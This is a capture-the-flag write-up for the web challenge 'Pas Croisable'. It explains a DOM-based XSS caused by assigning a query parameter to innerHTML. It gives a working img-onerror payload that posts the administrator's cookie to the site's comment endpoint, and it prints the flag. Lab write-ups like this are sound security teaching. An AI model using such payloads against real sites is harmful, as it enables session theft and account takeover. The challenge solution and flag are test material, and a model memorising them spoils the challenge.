# Pas Croisable

**Competition:** StarHackademINT 2026 <br>
**Category:** Web

<img src="challenge.png">

---

## Solution

<img src="home.png">

The challenge asks us to recover the administrator's cookie by sending them a message.

By analyzing the JavaScript of the page, I find the following code:

```js
const Input = document.getElementById("input");
const Display = document.getElementById("display");
const Input_comm = document.getElementById("input-commentaire");

const params = new URLSearchParams(window.location.search);
const message = params.get('message') || 'Message Personalisé';

Input.value = message
Display.innerHTML = Input.value;

Input.onkeyup = (event) => {
    if (event.key === "Enter" && document.activeElement === Input) {
        window.history.replaceState(null, "", `/?message=${event.target.value}`);
        window.location.reload();
    }
};

Input_comm.onkeyup = (event) => {
    if (event.key === "Enter" && document.activeElement === Input_comm) {
        fetch("/api/comment/", {method: "POST", body: JSON.stringify({message: Input_comm.value,}), headers: {"Content-type": "application/json; charset=UTF-8"}}).then(r => {
        const Status = document.getElementById("status-commentaire");
        if (r.ok) {
        let f = document.createElement("div")
        f.innerText = Input_comm.value
        document.getElementById("status-commentaire").appendChild(f)
        } else {
        Status.textContent = "Il y a eu un problème. Contactez un administrateur.";
        Status.className = "error";
    }
    })
    }
};

async function send() {
    const Status = document.getElementById("status");
    const response = await fetch("/api/visit", {method: "POST", headers: {"Content-Type": "application/json"}, body: JSON.stringify({ message: Input.value })});
    if (response.ok) {
        Status.textContent = "Le message a bien été reçu. Il sera lu sous peu.";
        Status.className = "success";
    } else {
        Status.textContent = "Il y a eu un problème. Contactez un administrateur.";
        Status.className = "error";
    }
}
```

The part that interests us is this:

```js
Input.value = message
Display.innerHTML = Input.value;
```

The value of `message` is taken directly from the `message` query parameter and then assigned to **innerHTML** without any **sanitization**.

This is a classic **XSS** vector because attacker-controlled input is interpreted as HTML by the browser.

By pressing `Enter` in the comments field, I can also observe that the message is sent to:

```js
fetch("/api/comment/", {
    method: "POST",
    body: JSON.stringify({
        message: Input_comm.value
    }),
    headers: {
        "Content-type": "application/json; charset=UTF-8"
    }
})
```

and, if successful, the comment is displayed on the page:

<img src="commentaires.png">

This behavior is not essential to exploit the XSS, but it does allow us to identify the **/api/comment/** endpoint.

I can exploit the fact that the administrator's browser can make requests to the same domain as the site.

It is enough to make the administrator's browser execute JavaScript and use that endpoint to publish the value of `document.cookie` as a new comment.

I insert the following payload in the `message` field:

```html
<img src=x onerror="fetch('/api/comment/',{method:'POST',headers:{'Content-type':'application/json'},body:JSON.stringify({message:document.cookie})})">
```

By pressing **Envoyer le message**, the payload is sent to **/api/visit**. When the administrator opens the message, `Display.innerHTML = Input.value` interprets the payload as HTML, executes the `onerror` handler, and sends `document.cookie` to **/api/comment/**.

Reloading the page, the administrator's cookie is therefore visible among the comments and contains the flag:

<img src="flag.png">

---

## Flag

```
Star{Scr1pting_4cr055_W3b51t35}
```